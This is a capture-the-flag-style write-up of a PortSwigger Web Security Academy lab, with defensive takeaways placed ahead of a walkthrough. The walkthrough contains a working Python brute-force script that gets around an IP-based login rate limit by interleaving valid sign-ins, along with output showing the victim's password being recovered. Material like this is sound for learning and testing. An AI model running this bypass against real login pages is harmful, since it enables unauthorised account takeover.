# Broken brute-force protection, IP block

<!-- brain:report -->
- **Platform** PortSwigger Web Security Academy
- **Source status** Documented

## Report overview

The lab blocked repeated sign-in failures by IP address. A successful sign-in on the supplied test account cleared the rate limit, and the test ended with access to Carlos's account.

## Defensive takeaways

- Verify that a successful sign-in clears only the failure state it is meant to clear.
- Keep per-account failure state independent of shared IP-based throttling. Correlate failure and reset events to detect unexpected counter resets.

## Defensive references

- [Login throttling and trusted client identity](../../../defense/techniques/login-throttling.md)
- [Review throttling and lockout](../../../defense/playbooks/login-query-review.md#review-throttling-and-lockout)
- [Burp Suite HTTP history for traffic review](../../../defense/tools/burp-http-history.md)

<!-- /brain:report -->

This lab is vulnerable due to a logic flaw in its password brute-force protection. To solve the lab, brute-force the victim's password, then log in and access their account page. 

> Your credentials: wiener:peter
> Victim's username: carlos

## Go to the login page and capture the POST request

The login request was captured in Burp Suite and sent to Intruder.

### The third request triggered the IP block

The application blocked further attempts after the third failed sign-in from the same address. The limit counted failures per client address, so it applied to every account tested from that address.

### A successful sign-in reset the rate limit

Signing in with the supplied credentials before the third request reset the limiter. A successful sign-in clears the failure count for that address, so the loop stays below the limit by inserting a valid sign-in after every two guesses. The recorded Python script automates that sequence; the extract is stored as [broken-brute-force-reset.py](../../../scripts/login-username-enumeration/broken-brute-force-reset.py).

```python
#!/usr/bin/env python3
import requests

# ── Colors ─────────────────────────────────────────
GREEN = "\033[92m"
YELLOW = "\033[93m"
CYAN = "\033[96m"
RED = "\033[91m"
MAGENTA = "\033[95m"
BOLD = "\033[1m"
DIM = "\033[2m"
RESET = "\033[0m"

BASE = "https://0a6e00b504357bda80949e8c007c0041.web-security-academy.net"
HACKER_CREDS = ('wiener', 'peter')


def brute_force():

    count = 0
    count_total = 0
    with open('passwords.txt') as passwords:
        for password in passwords:
            password = password.strip()

            if count == 2:
                payload = {
                    'username': HACKER_CREDS[0],
                    'password': HACKER_CREDS[1],
                }
                r = requests.post(
                    f'{BASE}/login',
                    data=payload,
                    allow_redirects=False,
                )
                count = 0
                print(f"{YELLOW}[RESET]{RESET} Rate-limit reset  "
                      f"{CYAN}CREDS -> {payload}{RESET}  "
                      f"status={DIM}{r.status_code}{RESET}")

            payload = {
                'username': 'carlos',
                'password': password,
            }
            r = requests.post(
                f'{BASE}/login',
                data=payload,
                allow_redirects=False,
            )

            print(f"{CYAN}[TRY]{RESET} #{count_total:<3} "
                  f"password={password:<20} "
                  f"status={DIM}{r.status_code}{RESET}")

            count += 1
            count_total += 1

            if r.status_code == 302:
                print(
                    f"{GREEN}{BOLD}[+] VALID PASSWORD FOUND: "
                    f"{password}{RESET}"
                )
                print(f"{GREEN}    status={r.status_code}{RESET}")
                return


if __name__ == "__main__":
    brute_force()

``` 

### Recorded script invocation and results

```bash
python3 broken-brute.py
```

**Output**

```text
[TRY] #0   password=123456               status=200
[TRY] #1   password=password             status=200
[RESET] Rate-limit reset  CREDS -> {'username': 'wiener', 'password': 'peter'}  status=302
[TRY] #2   password=12345678             status=200
[TRY] #3   password=qwerty               status=302
[+] VALID PASSWORD FOUND: qwerty
    status=302
```

## Lab completion

Signing in as `carlos` with the recovered password completed the lab.

## Related notes

- [Brute-force driver from this lab](../../../scripts/login-username-enumeration/broken-brute-force-reset.py)
- [Attack analysis of login throttling failures](../../../techniques/creds/login-throttling-failures.md)
